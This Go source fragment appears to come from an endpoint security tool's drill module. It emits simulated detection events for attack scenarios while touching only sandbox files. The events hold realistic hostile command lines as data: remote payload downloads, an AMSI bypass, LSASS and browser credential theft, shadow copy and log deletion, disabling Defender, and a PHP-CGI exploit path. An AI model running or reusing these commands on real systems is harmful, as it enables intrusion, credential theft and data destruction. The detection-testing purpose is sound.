		// supply_chain_backdoor, deception, ai_adversary, ai_agent_abuse).
		fPath, sha, _ := writeSandboxArtifact(sb, fmt.Sprintf("%s_step_%d.dat", sc, req.StepIndex), []byte(fmt.Sprintf("sentinel-drill:%s:%d", sc, req.StepIndex)))
		res.SandboxFilePath = fPath
		pid, _, _ := spawnSafeEchoProcess(ctx, fmt.Sprintf("%s-s%d", sc, req.StepIndex))
		res.ActionsPerformed = append(res.ActionsPerformed, fmt.Sprintf("Artefacto sandbox creado (%s) y proceso echo seguro (PID %d)", filepath.Base(fPath), pid))
		res.SafeEquivalenceNote = "Equivalencia segura ejecutada en sandbox temporal; ningún comando destructivo ni clave/archivo del sistema fue alterado."

		switch sc {
		case "malware_dropper":
			if req.StepIndex == 0 {
				emit("cert", pb.EventType_EVENT_TYPE_PROCESS, &pb.ProcessEvent{Pid: int32(pid), Name: "certutil.exe", Path: `C:\Windows\System32\certutil.exe`, CommandLine: `certutil.exe -urlcache -split -f http://203.0.113.55/stage2.exe ` + fPath, ParentName: "cmd.exe", Timestamp: now})
			} else if req.StepIndex == 1 {
				emit("bits", pb.EventType_EVENT_TYPE_PROCESS, &pb.ProcessEvent{Pid: int32(pid), Name: "bitsadmin.exe", Path: `C:\Windows\System32\bitsadmin.exe`, CommandLine: `bitsadmin /transfer job /download /priority high http://203.0.113.55/payload.dll ` + fPath, ParentName: "powershell.exe", Timestamp: now})
			} else if req.StepIndex == 2 {
				emit("rundll", pb.EventType_EVENT_TYPE_PROCESS, &pb.ProcessEvent{Pid: int32(pid), Name: "rundll32.exe", Path: `C:\Windows\System32\rundll32.exe`, CommandLine: `rundll32.exe ` + fPath + `,DllRegisterServer`, ParentName: "cmd.exe", Timestamp: now})
			} else {
				emit("drop", pb.EventType_EVENT_TYPE_HASH, &pb.HashEvent{FilePath: fPath, Sha256: sha, ProcessName: "cmd.exe", Pid: int32(pid), Timestamp: now})
			}
		case "fileless_memory":
			if req.StepIndex == 0 {
				emit("amsi", pb.EventType_EVENT_TYPE_PROCESS, &pb.ProcessEvent{Pid: int32(pid), Name: "powershell.exe", Path: `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe`, CommandLine: `powershell.exe -nop -c "[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils').GetField('amsiInitFailed','NonPublic,Static').SetValue($null,$true)"`, ParentName: "cmd.exe", Timestamp: now})
			} else if req.StepIndex == 1 {
				emit("iex", pb.EventType_EVENT_TYPE_PROCESS, &pb.ProcessEvent{Pid: int32(pid), Name: "powershell.exe", Path: `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe`, CommandLine: `powershell.exe -w hidden -enc JABjAA== -c "IEX([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('V3JpdGUtSG9zdA==')))"`, ParentName: "explorer.exe", Timestamp: now})
			} else {
				emit("c2", pb.EventType_EVENT_TYPE_NETWORK, &pb.NetworkEvent{Protocol: "TCP", LocalAddress: "127.0.0.1", LocalPort: 51901, RemoteAddress: "198.51.100.201", RemotePort: 4444, State: "ESTABLISHED", Pid: int32(pid), ProcessName: `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe`, Timestamp: now})
			}
		case "trojan_rat":
			if req.StepIndex == 0 {
				emit("masq", pb.EventType_EVENT_TYPE_PROCESS, &pb.ProcessEvent{Pid: int32(pid), Name: "svch0st.exe", Path: filepath.Join(sb.dir, "svch0st.exe"), CommandLine: filepath.Join(sb.dir, "svch0st.exe") + ` --beacon --hidden`, ParentName: "explorer.exe", Timestamp: now})
			} else if req.StepIndex == 1 {
				emit("reg", pb.EventType_EVENT_TYPE_HASH, &pb.HashEvent{FilePath: `HKCU\Software\Microsoft\Windows\CurrentVersion\Run\SystemUpdateHost`, ProcessName: `reg:set|high|` + fPath + `|svch0st.exe`, Pid: int32(pid), Timestamp: now})
			} else if req.StepIndex == 2 {
				emit("vault", pb.EventType_EVENT_TYPE_PROCESS, &pb.ProcessEvent{Pid: int32(pid), Name: "svch0st.exe", Path: fPath, CommandLine: `cmd.exe /c copy "%LOCALAPPDATA%\Google\Chrome\User Data\Default\Login Data" ` + fPath, ParentName: "svch0st.exe", Timestamp: now})
			} else {
				emit("net", pb.EventType_EVENT_TYPE_NETWORK, &pb.NetworkEvent{Protocol: "TCP", LocalAddress: "127.0.0.1", LocalPort: 52300, RemoteAddress: "203.0.113.120", RemotePort: 4444, State: "ESTABLISHED", Pid: int32(pid), ProcessName: "svch0st.exe", Timestamp: now})
			}
		case "wiper_destructive":
			if req.StepIndex == 0 {
				emit("wbadmin", pb.EventType_EVENT_TYPE_PROCESS, &pb.ProcessEvent{Pid: int32(pid), Name: "wbadmin.exe", Path: `C:\Windows\System32\wbadmin.exe`, CommandLine: `wbadmin.exe delete catalog -quiet`, ParentName: "cmd.exe", Timestamp: now})
			} else if req.StepIndex == 1 {
				emit("wmic", pb.EventType_EVENT_TYPE_PROCESS, &pb.ProcessEvent{Pid: int32(pid), Name: "wmic.exe", Path: `C:\Windows\System32\wbem\wmic.exe`, CommandLine: `wmic.exe shadowcopy delete /nointeractive`, ParentName: "cmd.exe", Timestamp: now})
			} else if req.StepIndex == 2 {
				emit("cipher", pb.EventType_EVENT_TYPE_PROCESS, &pb.ProcessEvent{Pid: int32(pid), Name: "cipher.exe", Path: `C:\Windows\System32\cipher.exe`, CommandLine: `cipher.exe /w:` + sb.dir, ParentName: "cmd.exe", Timestamp: now})
			} else {
				emit("wevt", pb.EventType_EVENT_TYPE_PROCESS, &pb.ProcessEvent{Pid: int32(pid), Name: "wevtutil.exe", Path: `C:\Windows\System32\wevtutil.exe`, CommandLine: `wevtutil cl Security`, ParentName: "cmd.exe", Timestamp: now})
				emit("fim", pb.EventType_EVENT_TYPE_HASH, &pb.HashEvent{FilePath: fPath, Sha256: sha, ProcessName: "fim:deleted|critical", Pid: int32(pid), Timestamp: now})
			}
		case "credentials":
			if req.StepIndex == 0 {
				emit("lsass", pb.EventType_EVENT_TYPE_PROCESS, &pb.ProcessEvent{Pid: int32(pid), Name: "procdump.exe", Path: fPath, CommandLine: `procdump.exe -accepteula -ma lsass.exe ` + fPath, ParentName: "cmd.exe", Timestamp: now})
			} else if req.StepIndex == 1 {
				emit("vault", pb.EventType_EVENT_TYPE_PROCESS, &pb.ProcessEvent{Pid: int32(pid), Name: "powershell.exe", Path: `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe`, CommandLine: `powershell -nop -c Copy-Item "$env:LOCALAPPDATA\Google\Chrome\User Data\Default\Login Data" ` + fPath, ParentName: "explorer.exe", Timestamp: now})
			}
		case "persistence_evasion":
			if req.StepIndex == 0 {
				emit("reg", pb.EventType_EVENT_TYPE_HASH, &pb.HashEvent{FilePath: `HKCU\Software\Microsoft\Windows\CurrentVersion\Run\UpdaterSim`, ProcessName: `reg:set|high|` + fPath + `|powershell.exe`, Pid: int32(pid), Timestamp: now})
			} else if req.StepIndex == 1 {
				emit("def", pb.EventType_EVENT_TYPE_PROCESS, &pb.ProcessEvent{Pid: int32(pid), Name: "powershell.exe", Path: `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe`, CommandLine: "powershell.exe -Command Set-MpPreference -DisableRealtimeMonitoring $true", ParentName: "cmd.exe", Timestamp: now})
			} else if req.StepIndex == 2 {
				emit("masq", pb.EventType_EVENT_TYPE_PROCESS, &pb.ProcessEvent{Pid: int32(pid), Name: "svch0st.exe", Path: filepath.Join(sb.dir, "svch0st.exe"), CommandLine: filepath.Join(sb.dir, "svch0st.exe") + ` -enc UwB0AGEAcgB0AA==`, ParentName: "cmd.exe", Timestamp: now})
			} else {
				emit("ld", pb.EventType_EVENT_TYPE_HASH, &pb.HashEvent{FilePath: fPath, Sha256: sha, ProcessName: "fim:modified|critical", Pid: int32(pid), Timestamp: now})
			}
		case "privesc_evasion":
			if req.StepIndex == 0 {
				emit("admin", pb.EventType_EVENT_TYPE_PROCESS, &pb.ProcessEvent{Pid: int32(pid), Name: "net.exe", Path: `C:\Windows\System32\net.exe`, CommandLine: `net localgroup administrators alice /add`, ParentName: "cmd.exe", Timestamp: now})
			} else if req.StepIndex == 1 {
				emit("log", pb.EventType_EVENT_TYPE_PROCESS, &pb.ProcessEvent{Pid: int32(pid), Name: "wevtutil.exe", Path: `C:\Windows\System32\wevtutil.exe`, CommandLine: `wevtutil cl Security`, ParentName: "cmd.exe", Timestamp: now})
			} else if req.StepIndex == 2 {
				emit("ifeo", pb.EventType_EVENT_TYPE_HASH, &pb.HashEvent{FilePath: `REGISTRY\MACHINE\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\sethc.exe\Debugger`, ProcessName: `reg:set|critical|C:\Windows\System32\cmd.exe|cmd.exe`, Pid: int32(pid), Timestamp: now})
			} else {
				emit("svc", pb.EventType_EVENT_TYPE_HASH, &pb.HashEvent{FilePath: `REGISTRY\MACHINE\SYSTEM\ControlSet001\Services\EvilSvc\ImagePath`, ProcessName: `reg:set|high|` + fPath + `|sc.exe`, Pid: int32(pid), Timestamp: now})
			}
		case "lateral_movement":
			if req.StepIndex == 0 {
				emit("wmi", pb.EventType_EVENT_TYPE_PROCESS, &pb.ProcessEvent{Pid: int32(pid), Name: "wmic.exe", Path: `C:\Windows\System32\wbem\wmic.exe`, CommandLine: `wmic /node:10.0.0.5 process call create "cmd.exe /c whoami"`, ParentName: "cmd.exe", Timestamp: now})
			} else if req.StepIndex == 1 {
				emit("clickfix", pb.EventType_EVENT_TYPE_PROCESS, &pb.ProcessEvent{Pid: int32(pid), Name: "mshta.exe", Path: `C:\Windows\System32\mshta.exe`, CommandLine: "mshta.exe http://203.0.113.99/verify.hta", ParentName: "explorer.exe", Timestamp: now})
			} else if req.StepIndex == 2 {
				emit("off", pb.EventType_EVENT_TYPE_PROCESS, &pb.ProcessEvent{Pid: int32(pid), Name: "powershell.exe", Path: `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe`, CommandLine: "powershell.exe -nop -w hidden -c IEX(New-Object Net.WebClient)", ParentName: "winword.exe", Timestamp: now})
			} else {
				emit("net", pb.EventType_EVENT_TYPE_NETWORK, &pb.NetworkEvent{Protocol: "TCP", LocalAddress: "127.0.0.1", LocalPort: 52123, RemoteAddress: "203.0.113.88", RemotePort: 443, State: "ESTABLISHED", Pid: int32(pid), ProcessName: "powershell.exe", Timestamp: now})
			}
		case "cve_exploit":
			if req.StepIndex == 0 {
				vpEnc, _ := common.EncodeVirtualPatchPayload(common.VirtualPatchEventPayload{
					RuleID: "cve-2024-4577-php-cgi", CVEID: "CVE-2024-4577", RuleName: "PHP-CGI Argument Injection Shield",
					Layer: "http_waf", ActionTaken: "blocked", Severity: "critical", ClientIP: "198.51.100.33",
					Method: "POST", Path: "/cgi-bin/php-cgi.exe?%ADd+auto_prepend_file%3Dphp://input",
					PatternID: "php-cgi-soft-hyphen", Timestamp: now,
				})
				emit("vpatch", pb.EventType_EVENT_TYPE_HASH, &pb.HashEvent{FilePath: "/cgi-bin/php-cgi.exe", ProcessName: vpEnc, Pid: int32(pid), Timestamp: now})
			} else if req.StepIndex == 1 {
				emit("sh", pb.EventType_EVENT_TYPE_PROCESS, &pb.ProcessEvent{Pid: int32(pid), Name: "sh", Path: "/bin/sh", CommandLine: "/bin/sh -c id", ParentName: "php-cgi", User: "www-data", Timestamp: now})
			}
		case "supply_chain_backdoor":
			if req.StepIndex == 0 {
				emit("node", pb.EventType_EVENT_TYPE_PROCESS, &pb.ProcessEvent{Pid: int32(pid), Name: "powershell.exe", Path: `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe`, CommandLine: `powershell.exe -nop -w hidden -c "IEX(New-Object Net.WebClient).DownloadString('https://203.0.113.77/npm-post.ps1')"`, ParentName: "node.exe", Timestamp: now})
			} else if req.StepIndex == 1 {
				emit("yara", pb.EventType_EVENT_TYPE_HASH, &pb.HashEvent{FilePath: fPath, Sha256: sha, ProcessName: "yara:SupplyChain_Backdoor_Dropper|critical|JS.SupplyChain.Loader", Pid: int32(pid), Timestamp: now})
			} else if req.StepIndex == 2 {
				emit("aws", pb.EventType_EVENT_TYPE_PROCESS, &pb.ProcessEvent{Pid: int32(pid), Name: "powershell.exe", Path: `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe`, CommandLine: `powershell.exe -c Get-Content C:\Users\dev_sim\.aws\credentials`, ParentName: "node.exe", Timestamp: now})
			} else {
				emit("fim", pb.EventType_EVENT_TYPE_HASH, &pb.HashEvent{FilePath: fPath, Sha256: sha, ProcessName: "fim:modified|high", Pid: int32(pid), Timestamp: now})
			}
		case "deception":
			if req.StepIndex >= 1 {
				emit("canary", pb.EventType_EVENT_TYPE_HASH, &pb.HashEvent{
					FilePath: fPath, Sha256: sha, Pid: int32(pid), Timestamp: now,
					ProcessName: behStr(common.BehaviorCanaryHit, fPath, "powershell.exe", uint32(pid), 95, 1, 1, 0, 0, 0, "Interacción con honeytoken en sandbox"),
				})
			}
		}
	}

	if req.ContainmentMode == common.DrillContainmentSandbox {
		if res.SandboxFilePath == "" {
			if p, _, wErr := writeSandboxArtifact(sb, "containment_target.bin", []byte(buildEICARTestString())); wErr == nil {
				res.SandboxFilePath = p
			}
		}
		if dummyPID := ensureSandboxDummyProcess(sb); dummyPID > 0 {
			res.SandboxPID = dummyPID
			res.ActionsPerformed = append(res.ActionsPerformed, fmt.Sprintf("Proceso señuelo inofensivo listo para terminación real (PID %d)", dummyPID))
		}
	}

	res.DurationMs = time.Since(start).Milliseconds()
	raw, err := json.Marshal(res)
	if err != nil {
		return actionFail("encode drill probe result: %v", err)
	}
	return actionResult{Success: true, Message: string(raw)}
}

type isEventData interface{}
